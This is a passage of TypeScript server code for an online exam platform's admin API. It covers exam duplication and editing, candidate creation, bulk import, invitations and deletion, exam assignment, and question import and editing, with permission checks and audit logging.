  for (const q of db.data!.questions.filter((x) => x.examId === src.id)) {
    const cq: Question = JSON.parse(JSON.stringify(q));
    cq.id = nanoid(10);
    cq.examId = clone.id;
    cq.sectionId = q.sectionId ? (secMap.get(q.sectionId) ?? null) : null;
    cq.updatedAt = now();
    clonedQuestions.push(cq);
  }
  // Save just the new exam and its questions, all together or not at all (this used to rewrite every table in the database),
  // and only then show them in the in-memory copy.
  await db.transaction(async (tx) => {
    await tx.upsert("exams", clone);
    await tx.upsertMany("questions", clonedQuestions);
  });
  db.data!.exams.push(clone);
  db.data!.questions.push(...clonedQuestions);
  await recordAudit(req, "exam.duplicated", `${src.title} → ${clone.title}`);
  res.json({ exam: clone });
});

app.get("/api/admin/exams/:id", requirePermission("exams.edit"), (req, res) => {
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const questions = db.data!.questions.filter((q) => q.examId === exam.id);
  const assignedIds = db.data!.registrations.filter((r) => r.examId === exam.id).map((r) => r.candidateId);
  res.json({ exam, questions, assignedIds, aiEnabled: aiEnabled() });
});

// ---- admin: candidates & assignment ----
// Batch 3 of the permission migration (see test/permissions.test.ts): the
// directory list stays GRADERS-equivalent via students.view; every write
// below was requireRole("admin") alone and maps to students.manage (or
// students.delete for the one actual account-deletion route).
app.get("/api/admin/candidates", requirePermission("students.view"), (req, res) => {
  const tenantId = currentTenantId(req);
  const candidates = db.data!.users
    .filter((u) => u.tenantId === tenantId && u.role === "candidate")
    .map((u) => ({ id: u.id, name: u.name, email: u.email }));
  res.json({ candidates });
});

app.post("/api/admin/candidates", requirePermission("students.manage"), async (req, res) => {
  const { name, email } = req.body ?? {};
  if (!name?.trim() || !email?.trim()) {
    return res.status(400).json({ error: "Name and email are required." });
  }
  // Email stays globally unique across the whole platform (see the
  // tenant-retrofit login design) — a match belonging to another tenant is
  // still a real, taken email, not a name collision to work around.
  const exists = db.data!.users.find((u) => u.email.toLowerCase() === String(email).trim().toLowerCase());
  if (exists) return res.status(409).json({ error: "An account with that email already exists." });
  const b = req.body ?? {};
  const tenantId = currentTenantId(req);
  const limitError = checkUsageLimit(tenantId, "students");
  if (limitError) return res.status(403).json({ error: limitError });
  // Never emailed or shown anywhere — the student sets their real password via
  // the setup link below. This hash only exists so passwordHash has a value.
  const placeholderPassword = "dti-" + nanoid(14);
  const user = {
    id: nanoid(10),
    tenantId: tenantId ?? undefined,
    email: String(email).trim(),
    passwordHash: await bcrypt.hash(placeholderPassword, BCRYPT_COST),
    name: String(name).trim(),
    role: "candidate" as const,
    gender: typeof b.gender === "string" ? b.gender : undefined,
    age: typeof b.age === "number" ? b.age : undefined,
    studentClass: typeof b.studentClass === "string" ? b.studentClass.trim() : undefined,
    phone: typeof b.phone === "string" && b.phone.trim() ? encryptString(b.phone.trim()) : undefined,
    departmentId: db.data!.departments.some((d) => d.id === b.departmentId && d.tenantId === tenantId) ? b.departmentId : undefined,
    programId: db.data!.programs.some((p) => p.id === b.programId && p.tenantId === tenantId) ? b.programId : undefined,
    mustChangePassword: true,
  };
  await db.insert("users", user); // saves just this row, then adds it to the in-memory copy
  await autoPlaceInClasses(tenantId, [user]);
  await recordAudit(req, "candidate.created", `${user.name} <${user.email}>`);
  const setupUrl = `${env.appUrl}/setup-password?token=${passwordSetupToken(user.id)}`;
  const mail = setupLinkEmail(user.name, user.email, setupUrl);
  // The account already exists: answer now and send the invitation in the background, instead of keeping the admin waiting on the
  // mail server (a slow or failing one made this click take 10+ seconds). "Resend invite" is there if it doesn't arrive.
  void sendMail(user.email, mail.subject, mail.text, mail.html, tenantId ?? undefined)
    .catch((e) => logger.error({ err: e, email: user.email }, "invitation email failed"));
  res.json({ user: { id: user.id, name: user.name, email: user.email } });
});

// Resend the onboarding email with a fresh setup link — for when the original
// never arrived (e.g. an SMTP outage) or its 72h window expired.
app.post("/api/admin/candidates/:id/resend-invite", requirePermission("students.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const user = db.data!.users.find((u) => u.id === req.params.id && u.tenantId === tenantId && u.role === "candidate");
  if (!user) return res.status(404).json({ error: "Student not found." });
  await recordAudit(req, "candidate.invite_resent", `${user.name} <${user.email}>`);
  const setupUrl = `${env.appUrl}/setup-password?token=${passwordSetupToken(user.id)}`;
  const mail = setupLinkEmail(user.name, user.email, setupUrl);
  const result = await sendMail(user.email, mail.subject, mail.text, mail.html, tenantId ?? undefined);
  res.json({ ok: result.delivery !== "failed", delivery: result.delivery, error: result.error });
});

app.post("/api/admin/candidates/bulk", requirePermission("students.manage"), async (req, res) => {
  const tenantId = currentTenantId(req);
  type Row = { name?: string; email?: string; studentRef?: string; studentClass?: string; gender?: string; age?: unknown; phone?: string };
  let rows: Row[] = Array.isArray(req.body?.rows) ? req.body.rows : [];
  if (typeof req.body?.csv === "string") {
    rows = parseCsvRows(req.body.csv).map((cells) => {
      const [name, email, studentRef] = cells.map((s) => s.trim());
      return { name, email, studentRef };
    });
  }
  const created: { name: string; email: string; tempPassword: string }[] = [];
  const createdUsers: User[] = [];
  const skipped: { email: string; reason: string }[] = [];
  for (const row of rows.slice(0, 1000)) {
    const name = (row?.name ?? "").trim();
    const email = (row?.email ?? "").trim();
    if (!name || !email || !email.includes("@")) { skipped.push({ email: email || "(blank)", reason: "Invalid name or email" }); continue; }
    if (db.data!.users.some((u) => u.email.toLowerCase() === email.toLowerCase())) { skipped.push({ email, reason: "Already exists" }); continue; }
    if (created.some((c) => c.email.toLowerCase() === email.toLowerCase())) { skipped.push({ email, reason: "Duplicate in file" }); continue; }
    const tempPassword = "dti-" + nanoid(14);
    const ageNum = Number(row?.age);
    const user: User = {
      id: nanoid(10), tenantId: tenantId ?? undefined, email, passwordHash: await bcrypt.hash(tempPassword, BCRYPT_COST), name, role: "candidate",
      gender: typeof row?.gender === "string" && row.gender.trim() ? row.gender.trim() : undefined,
      age: row?.age !== undefined && row?.age !== "" && Number.isFinite(ageNum) ? ageNum : undefined,
      studentClass: typeof row?.studentClass === "string" && row.studentClass.trim() ? row.studentClass.trim() : undefined,
      phone: typeof row?.phone === "string" && row.phone.trim() ? encryptString(row.phone.trim()) : undefined,
      mustChangePassword: true,
    };
    db.data!.users.push(user);
    createdUsers.push(user);
    created.push({ name, email, tempPassword });
  }
  // Targeted per-row writes instead of a full-mirror db.write() flush — a bulk
  // import of hundreds of students shouldn't re-serialize every other table.
  for (const user of createdUsers) await db.upsert("users", user);
  await autoPlaceInClasses(tenantId, createdUsers);
  if (created.length) await recordAudit(req, "candidates.imported", `${created.length} student${created.length === 1 ? "" : "s"}`);
  // Respond as soon as the accounts exist — don't make the admin's browser wait
  // on N sequential SMTP sends (which previously could exceed the client's
  // request timeout for a large import, aborting the connection mid-batch and
  // silently killing every invitation email after wherever the loop had reached).
  res.json({ created, skipped });
  for (const c of created) {
    try {
      const user = createdUsers.find((u) => u.email === c.email)!;
      const setupUrl = `${env.appUrl}/setup-password?token=${passwordSetupToken(user.id)}`;
      const mail = setupLinkEmail(c.name, c.email, setupUrl);
      await sendMail(c.email, mail.subject, mail.text, mail.html, tenantId ?? undefined);
    } catch (e) {
      logger.error({ err: e, email: c.email }, "bulk-import invitation email failed");
    }
  }
});

// Batch 8 of the permission migration (see test/permissions.test.ts): every
// mapping here reuses an established key against its already-correct default
// bundle. communication.view_log is the email delivery log (should have been
// part of Batch 2's communication group, caught here instead).
app.get("/api/admin/emails", requirePermission("communication.view_log"), async (req, res) => {
  const tenantId = currentTenantId(req);
  res.json({ emails: tenantId ? await emailStore.recentForTenant(tenantId, 100) : [] });
});

/** Bulk-remove disposable data created by scripts/load-test.mjs (candidate
 *  accounts with a @test.local email, and exams titled "Load Test Exam*") in a
 *  single filter pass + single db.write(), instead of N one-by-one deletes
 *  (each of which does its own full-mirror write — O(n²) for N accounts). */
app.post("/api/admin/dev/purge-load-test-data", requireRole("admin"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const isLoadTestUser = (u: User) => u.role === "candidate" && u.tenantId === tenantId && u.email.endsWith("@test.local");
  const removedUserIds = new Set(db.data!.users.filter(isLoadTestUser).map((u) => u.id));
  const removedExamIds = new Set(db.data!.exams.filter((e) => e.tenantId === tenantId && e.title.startsWith("Load Test Exam")).map((e) => e.id));
  const attemptIds = db.data!.attempts
    .filter((a) => removedUserIds.has(a.candidateId) || removedExamIds.has(a.examId))
    .map((a) => a.id);

  const removedCounts = {
    users: removedUserIds.size, exams: removedExamIds.size,
    registrations: db.data!.registrations.filter((r) => removedUserIds.has(r.candidateId) || removedExamIds.has(r.examId)).length,
    questions: db.data!.questions.filter((q) => removedExamIds.has(q.examId)).length,
    attempts: attemptIds.length,
  };

  db.data!.users = db.data!.users.filter((u) => !removedUserIds.has(u.id));
  db.data!.exams = db.data!.exams.filter((e) => !removedExamIds.has(e.id));
  db.data!.questions = db.data!.questions.filter((q) => !removedExamIds.has(q.examId));
  db.data!.registrations = db.data!.registrations.filter((r) => !removedUserIds.has(r.candidateId) && !removedExamIds.has(r.examId));
  db.data!.attempts = db.data!.attempts.filter((a) => !removedUserIds.has(a.candidateId) && !removedExamIds.has(a.examId));
  db.data!.certificates = db.data!.certificates.filter((c) => !removedUserIds.has(c.candidateId));
  await answerStore.removeForAttempts(attemptIds);
  await proctorStore.removeForAttempts(attemptIds);
  await snapshotStore.removeForAttempts(attemptIds);
  await db.write();
  await recordAudit(req, "dev.purge_load_test_data", JSON.stringify(removedCounts));
  res.json({ ok: true, removed: removedCounts });
});

app.patch("/api/admin/candidates/:id/password", requirePermission("students.manage"), validate(passwordResetSchema), async (req, res) => {
  const user = db.data!.users.find((u) => u.id === req.params.id && u.tenantId === currentTenantId(req) && u.role === "candidate");
  if (!user) return res.status(404).json({ error: "Candidate not found." });
  const { password } = req.body ?? {};
  if (!password || String(password).length < 12) {
    return res.status(400).json({ error: "Password must be at least 12 characters." });
  }
  user.passwordHash = await bcrypt.hash(String(password), BCRYPT_COST);
  user.mustChangePassword = true;
  user.tokenVersion = (user.tokenVersion ?? 0) + 1; // revoke the candidate's existing sessions
  await db.upsert("users", user);
  res.json({ ok: true });
});

app.delete("/api/admin/candidates/:id", requirePermission("students.delete"), async (req, res) => {
  const id = req.params.id;
  const user = db.data!.users.find((u) => u.id === id && u.tenantId === currentTenantId(req) && u.role === "candidate");
  if (!user) return res.status(404).json({ error: "Candidate not found." });
  const attemptIds = db.data!.attempts.filter((a) => a.candidateId === id).map((a) => a.id);
  const registrationIds = db.data!.registrations.filter((r) => r.candidateId === id).map((r) => r.id);
  const certificateIds = db.data!.certificates.filter((c) => c.candidateId === id).map((c) => c.id);
  db.data!.users = db.data!.users.filter((u) => u.id !== id);
  db.data!.registrations = db.data!.registrations.filter((r) => r.candidateId !== id);
  db.data!.attempts = db.data!.attempts.filter((a) => a.candidateId !== id);
  db.data!.certificates = db.data!.certificates.filter((c) => c.candidateId !== id);
  const changedClasses: typeof db.data.classes = [];
  for (const cls of db.data!.classes) {
    if (cls.tenantId === user.tenantId && cls.memberIds.includes(id as string)) { cls.memberIds = cls.memberIds.filter((m) => m !== id); changedClasses.push(cls); }
  }
  await answerStore.removeForAttempts(attemptIds);
  await proctorStore.removeForAttempts(attemptIds);
  await snapshotStore.removeForAttempts(attemptIds);
  // Remove just this student's rows (and fix the classes they were in), all together — not a rewrite of the whole database.
  await db.transaction(async (tx) => {
    await tx.removeMany("users", [id as string]);
    await tx.removeMany("registrations", registrationIds);
    await tx.removeMany("attempts", attemptIds);
    await tx.removeMany("certificates", certificateIds);
    await tx.upsertMany("classes", changedClasses);
  });
  res.json({ ok: true });
});

app.post("/api/admin/exams/:id/assignments", requirePermission("exams.edit"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === tenantId);
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const candidateId: string = req.body?.candidateId;
  const candidate = db.data!.users.find((u) => u.id === candidateId && u.tenantId === tenantId && u.role === "candidate");
  if (!candidate) return res.status(400).json({ error: "Unknown candidate." });
  const exists = db.data!.registrations.find((r) => r.examId === exam.id && r.candidateId === candidateId);
  if (!exists) {
    db.data!.registrations.push({
      id: nanoid(10), tenantId: tenantId ?? undefined, examId: exam.id, candidateId,
      status: "registered", approval: "pending", scheduledStart: null, systemCheckPassed: false, createdAt: now(),
    });
    await db.upsert("registrations", db.data!.registrations[db.data!.registrations.length - 1]);
  }
  res.json({ ok: true });
});

app.post("/api/admin/exams/:id/assign-bulk", requirePermission("exams.edit"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === tenantId);
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const candidateIds: string[] = Array.isArray(req.body?.candidateIds) ? req.body.candidateIds : [];
  const confirm = req.body?.confirm === true;
  let assigned = 0, confirmed = 0;
  const toNotify: Registration[] = [];
  const touched: Registration[] = [];
  for (const cid of candidateIds) {
    const cand = db.data!.users.find((u) => u.id === cid && u.tenantId === tenantId && u.role === "candidate");
    if (!cand) continue;
    let reg = db.data!.registrations.find((r) => r.examId === exam.id && r.candidateId === cid);
    if (!reg) {
      reg = {
        id: nanoid(10), tenantId: tenantId ?? undefined, examId: exam.id, candidateId: cid,
        status: "registered", approval: confirm ? "confirmed" : "pending",
        scheduledStart: null, systemCheckPassed: false, createdAt: now(),
      };
      db.data!.registrations.push(reg);
      assigned++;
      touched.push(reg);
      if (confirm) { confirmed++; toNotify.push(reg); }
    } else if (confirm && reg.approval !== "confirmed") {
      reg.approval = "confirmed";
      confirmed++;
      touched.push(reg);
      toNotify.push(reg);
    }
  }
  for (const r of touched) await db.upsert("registrations", r);
  void notifyRegisteredMany(toNotify); // students hear about it; the admin isn't kept waiting
  res.json({ assigned, confirmed });
});

app.delete("/api/admin/exams/:id/assignments/:candidateId", requirePermission("exams.edit"), async (req, res) => {
  const { id, candidateId } = req.params;
  const tenantId = currentTenantId(req);
  const exam = db.data!.exams.find((e) => e.id === id && e.tenantId === tenantId);
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  // Don't unassign a candidate who already has an attempt (preserve their record).
  const hasAttempt = db.data!.attempts.some((a) => a.examId === id && a.candidateId === candidateId);
  if (hasAttempt) return res.status(409).json({ error: "Candidate already started this exam." });
  const removedRegistrationIds = db.data!.registrations.filter((r) => r.examId === id && r.candidateId === candidateId).map((r) => r.id);
  db.data!.registrations = db.data!.registrations.filter(
    (r) => !(r.examId === id && r.candidateId === candidateId),
  );
  await db.removeMany("registrations", removedRegistrationIds);
  res.json({ ok: true });
});

app.patch("/api/admin/exams/:id", requirePermission("exams.edit"), async (req, res) => {
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const b = req.body ?? {};
  if (typeof b.title === "string") exam.title = b.title;
  if (typeof b.code === "string") exam.code = b.code;
  if (typeof b.description === "string") exam.description = b.description;
  if (typeof b.subject === "string") exam.subject = b.subject.slice(0, 80);
  if ("coverImage" in b) {
    const ci = b.coverImage;
    // Only accept a reasonably-sized image data URL; anything else clears it.
    exam.coverImage = typeof ci === "string" && ci.startsWith("data:image/") && ci.length < 1_500_000 ? ci : null;
  }
  const touchedAttempts: Attempt[] = [];
  if (typeof b.durationMinutes === "number") {
    const newDur = Math.max(1, Math.floor(b.durationMinutes));
    if (newDur !== exam.durationMinutes) {
      exam.durationMinutes = newDur;
      // Push the new duration to every in-progress attempt so the student's live
      // countdown updates on their next /control poll (≤ 3.5 s away).
      for (const a of db.data!.attempts) {
        if (a.examId === exam.id && a.status === "in_progress") {
          a.durationMinutes = newDur;
          touchedAttempts.push(a);
        }
      }
    }
  }
  if (typeof b.passingScore === "number") exam.passingScore = Math.min(100, Math.max(0, b.passingScore));
  if (typeof b.proctored === "boolean") exam.proctored = b.proctored;
  if (typeof b.practice === "boolean") exam.practice = b.practice;
  if (b.enrollment === "open" || b.enrollment === "assigned") exam.enrollment = b.enrollment;
  if ("availableFrom" in b) exam.availableFrom = b.availableFrom || null;
  if ("availableUntil" in b) exam.availableUntil = b.availableUntil || null;
  if (typeof b.shuffleQuestions === "boolean") exam.shuffleQuestions = b.shuffleQuestions;
  if (typeof b.shuffleOptions === "boolean") exam.shuffleOptions = b.shuffleOptions;
  if ("questionsPerAttempt" in b) {
    const n = Number(b.questionsPerAttempt);
    exam.questionsPerAttempt = Number.isFinite(n) && n > 0 ? Math.floor(n) : null;
  }
  if (Array.isArray(b.resources)) {
    exam.resources = b.resources
      // Only web links (http/https): a link with another scheme (javascript:, data:, file: …) is dropped.
      .filter((r: { url?: unknown }) => r && typeof r.url === "string" && /^https?:\/\//i.test(r.url.trim()))
      .slice(0, 20)
      .map((r: { label?: unknown; url: string }) => ({ label: String(r.label ?? r.url).slice(0, 120).trim(), url: String(r.url).slice(0, 500).trim() }));
  }
  if (typeof b.negativeMarking === "number") exam.negativeMarking = Math.max(0, Math.min(1, b.negativeMarking));
  if (typeof b.partialCredit === "boolean") exam.partialCredit = b.partialCredit;
  if (b.gradeScale && typeof b.gradeScale === "object") {
    const mode = ["none", "add", "multiply"].includes(b.gradeScale.mode) ? b.gradeScale.mode : "none";
    exam.gradeScale = { mode, value: Number.isFinite(Number(b.gradeScale.value)) ? Number(b.gradeScale.value) : 0 };
  }
  if (Array.isArray(b.gradeBands)) exam.gradeBands = cleanBands(b.gradeBands);
  if ("resultsReleaseAt" in b) exam.resultsReleaseAt = b.resultsReleaseAt || null;
  if (typeof b.anonymousGrading === "boolean") exam.anonymousGrading = b.anonymousGrading;
  if (Array.isArray(b.sections)) {
    exam.sections = b.sections
      .filter((sct: { title?: unknown }) => sct && typeof sct.title === "string")
      .map((sct: { id?: unknown; title: string; instructions?: unknown; drawCount?: unknown; timeLimitMinutes?: unknown }) => ({
        id: String(sct.id || nanoid(6)), title: String(sct.title).slice(0, 200),
        instructions: typeof sct.instructions === "string" ? sct.instructions.slice(0, 2000) : undefined,
        drawCount: Number.isFinite(Number(sct.drawCount)) && Number(sct.drawCount) > 0 ? Math.floor(Number(sct.drawCount)) : undefined,
        timeLimitMinutes: Number.isFinite(Number(sct.timeLimitMinutes)) && Number(sct.timeLimitMinutes) > 0 ? Math.floor(Number(sct.timeLimitMinutes)) : undefined,
      }));
  }
  if (b.lockdown && typeof b.lockdown === "object") {
    exam.lockdown = { ...DEFAULT_LOCKDOWN, ...exam.lockdown, ...b.lockdown };
    if (typeof exam.lockdown.violationLimit === "number") {
      exam.lockdown.violationLimit = Math.max(0, Math.floor(exam.lockdown.violationLimit));
    }
    // Normalise Safe Exam Browser settings so verification has clean inputs.
    const ld = exam.lockdown;
    ld.requireSafeExamBrowser = !!ld.requireSafeExamBrowser;
    ld.requireOrioleBrowser = !!ld.requireOrioleBrowser;
    const cleanKeys = (v: unknown) => Array.isArray(v) ? v.map((x) => String(x).trim()).filter(Boolean) : [];
    ld.sebConfigKeys = cleanKeys(ld.sebConfigKeys);
    ld.sebBrowserExamKeys = cleanKeys(ld.sebBrowserExamKeys);
    ld.sebLaunchUrl = typeof ld.sebLaunchUrl === "string" ? ld.sebLaunchUrl.trim() : "";
    // Normalise Calculator + Power Management settings the same way.
    ld.calculatorEnabled = !!ld.calculatorEnabled;
    if (!["basic", "scientific"].includes(ld.calculatorType ?? "")) ld.calculatorType = "basic";
    if (!["floating", "sidebar"].includes(ld.calculatorPosition ?? "")) ld.calculatorPosition = "floating";
    ld.calculatorAllowKeyboard = ld.calculatorAllowKeyboard !== false;
    ld.calculatorSaveHistory = !!ld.calculatorSaveHistory;
    ld.calculatorRememberState = ld.calculatorRememberState !== false;
    ld.wakeLockEnabled = !!ld.wakeLockEnabled;
    if (!["continue", "warn", "notify_invigilator"].includes(ld.wakeLockFailureAction ?? "")) ld.wakeLockFailureAction = "warn";
    if (!["continue", "pause", "auto_submit", "flag"].includes(ld.wakeLockResumeAction ?? "")) ld.wakeLockResumeAction = "continue";
  }
  // Targeted upserts instead of a full-mirror db.write(): this handler fires on
  // every debounced settings edit (and duration changes touch every in-progress
  // attempt), so flushing all 15 mirrored tables here would mean a single field
  // tweak stalls the shared database behind a full historical-data rewrite —
  // exactly the kind of latency spike active students polling /control would feel.
  await db.upsert("exams", exam);
  for (const a of touchedAttempts) await db.upsert("attempts", a);
  res.json({ exam });
});

app.delete("/api/admin/exams/:id", requirePermission("exams.delete"), async (req, res) => {
  const examId = req.params.id;
  const exam = db.data!.exams.find((e) => e.id === examId && e.tenantId === currentTenantId(req));
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  // Cascade: remove the exam and everything tied to it (no orphaned records).
  const attemptIds = db.data!.attempts.filter((a) => a.examId === examId).map((a) => a.id);
  const questionIds = db.data!.questions.filter((q) => q.examId === examId).map((q) => q.id);
  const registrationIds = db.data!.registrations.filter((r) => r.examId === examId).map((r) => r.id);
  const certificateIds = db.data!.certificates.filter((c) => c.examId === examId).map((c) => c.id);
  db.data!.exams = db.data!.exams.filter((e) => e.id !== examId);
  db.data!.questions = db.data!.questions.filter((q) => q.examId !== examId);
  db.data!.registrations = db.data!.registrations.filter((r) => r.examId !== examId);
  db.data!.attempts = db.data!.attempts.filter((a) => a.examId !== examId);
  db.data!.certificates = db.data!.certificates.filter((c) => c.examId !== examId);
  await answerStore.removeForAttempts(attemptIds);
  await proctorStore.removeForAttempts(attemptIds);
  await snapshotStore.removeForAttempts(attemptIds);
  // Remove just this exam's rows, all together — not a rewrite of the whole database.
  await db.transaction(async (tx) => {
    await tx.removeMany("exams", [exam.id]);
    await tx.removeMany("questions", questionIds);
    await tx.removeMany("registrations", registrationIds);
    await tx.removeMany("attempts", attemptIds);
    await tx.removeMany("certificates", certificateIds);
  });
  await recordAudit(req, "exam.deleted", `Deleted exam ${examId}`);
  res.json({ ok: true });
});

app.post("/api/admin/exams/:id/questions", requirePermission("exams.edit"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === tenantId);
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const type: Question["type"] = req.body?.type ?? "mcq";
  const q: Question = { id: nanoid(10), tenantId: tenantId ?? undefined, examId: exam.id, type, prompt: "", points: 10, ...questionDefaults(type) };
  db.data!.questions.push(q);
  await db.upsert("questions", q); // just this row — not a rewrite of every table
  res.json({ question: q });
});

// Bulk-import questions into an exam (client parses CSV → array of drafts).
app.post("/api/admin/exams/:id/questions/import", requirePermission("exams.edit"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === tenantId);
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const rows = Array.isArray(req.body?.questions) ? req.body.questions : [];
  if (!rows.length) return res.status(400).json({ error: "No questions to import." });
  const TYPES: Question["type"][] = ["mcq", "multi_select", "true_false", "short", "numeric", "essay", "code"];
  let created = 0;
  const importedQuestions: Question[] = [];
  for (const r of rows.slice(0, 500)) {
    const prompt = String(r?.prompt ?? "").trim();
    if (!prompt) continue;
    const type: Question["type"] = TYPES.includes(r?.type) ? r.type : "mcq";
    const options = Array.isArray(r?.options)
      ? r.options.map(String)
      : typeof r?.options === "string" && r.options.trim()
        ? r.options.split("|").map((s: string) => s.trim()).filter(Boolean)
        : undefined;
    const q: Question = {
      id: nanoid(10), tenantId: tenantId ?? undefined, examId: exam.id, type,
      prompt: prompt.slice(0, 2000),
      points: Number(r?.points) > 0 ? Math.floor(Number(r.points)) : 1,
      ...questionDefaults(type),
    };
    if (type === "true_false") q.options = ["True", "False"];
    else if (options && (type === "mcq" || type === "multi_select")) q.options = options;
    if (typeof r?.correctAnswer === "string" && r.correctAnswer.trim()) q.correctAnswer = r.correctAnswer.trim();
    importedQuestions.push(q);
    created++;
  }
  // Save only the new questions (batched), then show them in the in-memory copy — not a rewrite of every table.
  await db.upsertMany("questions", importedQuestions);
  db.data!.questions.push(...importedQuestions);
  await recordAudit(req, "questions.imported", `${created} into ${exam.title}`);
  res.json({ created });
});

// Clone existing bank questions into this exam (reuse across exams — "pick from bank").
app.post("/api/admin/exams/:id/questions/clone", requirePermission("exams.edit"), async (req, res) => {
  const tenantId = currentTenantId(req);
  const exam = db.data!.exams.find((e) => e.id === req.params.id && e.tenantId === tenantId);
  if (!exam) return res.status(404).json({ error: "Exam not found." });
  const ids: string[] = Array.isArray(req.body?.questionIds) ? req.body.questionIds.map(String) : [];
  const created: Question[] = [];
  for (const qid of ids) {
    const src = db.data!.questions.find((q) => q.id === qid && q.tenantId === tenantId);
    if (!src) continue;
    const copy: Question = JSON.parse(JSON.stringify(src));
    copy.id = nanoid(10);
    copy.examId = exam.id;
    copy.sectionId = null; // land in General — the author can re-file it
    copy.updatedAt = now();
    created.push(copy);
  }
  await db.upsertMany("questions", created); // just the copies, batched
  db.data!.questions.push(...created);
  await recordAudit(req, "questions.cloned", `${created.length} into ${exam.title}`);
  res.json({ created });
});

app.patch("/api/admin/questions/:id", requirePermission("exams.edit"), async (req, res) => {
  const q = db.data!.questions.find((x) => x.id === req.params.id && x.tenantId === currentTenantId(req));
  if (!q) return res.status(404).json({ error: "Question not found." });
  const b = req.body ?? {};
  if (typeof b.type === "string" && b.type !== q.type) {
    q.type = b.type;
    Object.assign(q, questionDefaults(b.type));
  }
  if (typeof b.prompt === "string") q.prompt = b.prompt;
  if (Array.isArray(b.options)) q.options = b.options.map(String);
  if (typeof b.correctAnswer === "string") q.correctAnswer = b.correctAnswer;
  if (Array.isArray(b.acceptedAnswers)) q.acceptedAnswers = b.acceptedAnswers.map(String).filter(Boolean);
  if (Array.isArray(b.correctAnswers)) q.correctAnswers = b.correctAnswers.map(String).filter(Boolean);
  if (typeof b.tolerance === "number") q.tolerance = Math.max(0, b.tolerance);
  if ("sectionId" in b) q.sectionId = b.sectionId ? String(b.sectionId) : null;
  if (b.difficulty === "easy" || b.difficulty === "medium" || b.difficulty === "hard") q.difficulty = b.difficulty;
  if (typeof b.explanation === "string") q.explanation = b.explanation.slice(0, 4000);
  if (Array.isArray(b.tags)) q.tags = b.tags.map((t: unknown) => String(t).trim()).filter(Boolean);
  if (Array.isArray(b.matchPairs)) {
    q.matchPairs = b.matchPairs
      .filter((p: unknown): p is { left?: unknown; right?: unknown } => !!p && typeof p === "object")
      .map((p: { left?: unknown; right?: unknown }) => ({ left: String(p.left ?? ""), right: String(p.right ?? "") }));
  }
  if (Array.isArray(b.sequence)) q.sequence = b.sequence.map(String);
  if (Array.isArray(b.blanks)) {
    q.blanks = b.blanks.map((arr: unknown) => (Array.isArray(arr) ? arr.map(String).map((s) => s.trim()).filter(Boolean) : []));
  }
  if (typeof b.imageUrl === "string") q.imageUrl = b.imageUrl;
  if (Array.isArray(b.hotspots)) {
    const cl = (n: unknown) => Math.max(0, Math.min(100, Number(n) || 0));
    q.hotspots = b.hotspots
      .filter((r: unknown): r is Record<string, unknown> => !!r && typeof r === "object")
      .map((r: Record<string, unknown>) => ({ x: cl(r.x), y: cl(r.y), w: cl(r.w), h: cl(r.h) }));
  }
  if (Array.isArray(b.rubric)) {
    const crit: RubricCriterion[] = b.rubric
      .filter((c: { label?: unknown }) => c && typeof c.label === "string")
      .map((c: { id?: unknown; label: string; maxPoints?: unknown }) => ({
        id: String(c.id || nanoid(6)), label: String(c.label), maxPoints: Math.max(0, Math.round(Number(c.maxPoints) || 0)),
      }));
    q.rubric = crit;
    // When a rubric is defined, the question's points are the sum of its criteria.
    if (crit.length) q.points = crit.reduce((s, c) => s + c.maxPoints, 0);
  }
  if (typeof b.points === "number" && !(q.rubric?.length)) q.points = Math.max(0, b.points);
  if (typeof b.codeLanguage === "string") q.codeLanguage = b.codeLanguage;
  if (typeof b.starterCode === "string") q.starterCode = b.starterCode;
  if (Array.isArray(b.testCases)) {
    q.testCases = b.testCases
      .filter((t: unknown): t is { input?: unknown; expected?: unknown } => !!t && typeof t === "object")
      .map((t: { input?: unknown; expected?: unknown }) => ({ input: String(t.input ?? ""), expected: String(t.expected ?? "") }));
  }
  // ── media_comprehension ──
  if (["audio", "video", "image", "pdf", "passage"].includes(b.mediaKind)) q.mediaKind = b.mediaKind;
  if (Array.isArray(b.mediaAssetIds)) q.mediaAssetIds = b.mediaAssetIds.map(String).filter(Boolean);
  if (typeof b.mediaExternalUrl === "string") {
    if (!b.mediaExternalUrl.trim()) q.mediaExternalUrl = undefined;
    else {
      try {
        const u = new URL(b.mediaExternalUrl.trim());
        if (u.protocol === "http:" || u.protocol === "https:") q.mediaExternalUrl = u.toString();
      } catch { /* invalid URL — leave the existing value in place */ }
    }
  }
  if (typeof b.passageText === "string") q.passageText = b.passageText.slice(0, 50_000);
  if ("passageGroupId" in b) q.passageGroupId = b.passageGroupId ? String(b.passageGroupId) : undefined;
  if (b.mediaConfig && typeof b.mediaConfig === "object") {
    const mc = b.mediaConfig as Record<string, unknown>;
    q.mediaConfig = {
      allowSeek: typeof mc.allowSeek === "boolean" ? mc.allowSeek : q.mediaConfig?.allowSeek,
      replayLimit: typeof mc.replayLimit === "number" ? Math.max(0, Math.floor(mc.replayLimit)) : q.mediaConfig?.replayLimit,
      autoplay: typeof mc.autoplay === "boolean" ? mc.autoplay : q.mediaConfig?.autoplay,
      playbackSpeedControl: typeof mc.playbackSpeedControl === "boolean" ? mc.playbackSpeedControl : q.mediaConfig?.playbackSpeedControl,
      countdownSeconds: typeof mc.countdownSeconds === "number" ? Math.max(0, Math.min(30, Math.floor(mc.countdownSeconds))) : q.mediaConfig?.countdownSeconds,
      preventDownload: typeof mc.preventDownload === "boolean" ? mc.preventDownload : (q.mediaConfig?.preventDownload ?? true),
